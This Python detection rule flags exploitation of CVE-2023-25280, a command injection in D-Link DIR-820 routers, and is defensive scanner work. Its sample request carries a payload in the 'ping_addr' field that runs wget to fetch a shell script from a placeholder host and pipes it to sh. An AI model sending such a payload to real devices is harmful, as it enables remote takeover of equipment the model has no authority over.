from detection.rules.rule import Rule, Route, Extract, Sample


class Cve_2023_25280(Rule):

    cve = "CVE-2023-25280"
    description = "D-Link DIR-820 ping.ccp command injection"
    tags = ('kev', 'iot', 'rce')
    routes = (Route('POST', path='/ping.ccp', extract=Extract('form', 'ping_addr')),)
    samples = (
        Sample('POST', '/ping.ccp',
               body='ccp_act=ping_v4&ping_addr=%24%28wget%20http%3A%2F%2F203.0.113.5%2Fd.sh%20-O-%7Csh%29',
               command='$(wget http://203.0.113.5/d.sh -O-|sh)'),
    )
